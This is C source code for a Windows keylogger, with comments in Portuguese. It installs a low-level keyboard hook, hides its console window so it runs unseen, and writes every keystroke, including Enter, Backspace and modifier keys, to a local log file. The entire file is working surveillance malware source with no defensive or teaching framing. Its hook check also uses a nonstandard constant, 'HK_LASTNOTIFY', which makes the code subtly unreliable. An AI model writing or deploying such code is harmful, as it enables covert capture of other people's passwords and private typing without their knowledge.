#include <windows.h>
#include <stdio.h>

// Hook handle
HHOOK hhkLowLevelKybd;

// Função que processa cada tecla capturada
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HK_LASTNOTIFY) {
        return CallNextHookEx(hhkLowLevelKybd, nCode, wParam, lParam);
    }

    if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
        KBDLLHOOKSTRUCT *pKeyBoard = (KBDLLHOOKSTRUCT *)lParam;
        DWORD vkCode = pKeyBoard->vkCode;

        FILE *file = fopen("log.txt", "a+");
        if (file == NULL) return CallNextHookEx(hhkLowLevelKybd, nCode, wParam, lParam);

        // Tratamento de teclas especiais para tornar o log legível
        if (vkCode == VK_RETURN) fprintf(file, "[ENTER]\n");
        else if (vkCode == VK_SPACE) fprintf(file, " ");
        else if (vkCode == VK_BACK) fprintf(file, "[BACKSPACE]");
        else if (vkCode == VK_TAB) fprintf(file, "[TAB]");
        else if (vkCode == VK_SHIFT) fprintf(file, "[SHIFT]");
        else if (vkCode == VK_CONTROL) fprintf(file, "[CTRL]");
        else if (vkCode == VK_ESCAPE) fprintf(file, "[ESC]");
        else {
            // Converte o código da tecla para caractere ASCII
            char key = MapVirtualKey(vkCode, MAPVK_VK_TO_CHAR);
            fprintf(file, "%c", key);
        }
        fclose(file);
    }
    return CallNextHookEx(hhkLowLevelKybd, nCode, wParam, lParam);
}

int main() {
    // Oculta a janela do console para rodar em background
    HWND hWnd = GetConsoleWindow();
    ShowWindow(hWnd, SW_HIDE);

    // Instala o hook de teclado de baixo nível
    hhkLowLevelKybd = SetWindowsHookEx(WH_KEYBOARD_LL, LowLevelKeyboardProc, GetModuleHandle(NULL), 0);

    if (!hhkLowLevelKybd) {
        fprintf(stderr, "Falha ao instalar o hook\n");
        return 1;
    }

    // Loop de mensagens necessário para que o hook funcione
    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    // Remove o hook ao encerrar
    UnhookWindowsHookEx(hhkLowLevelKybd);
    return 0;
}
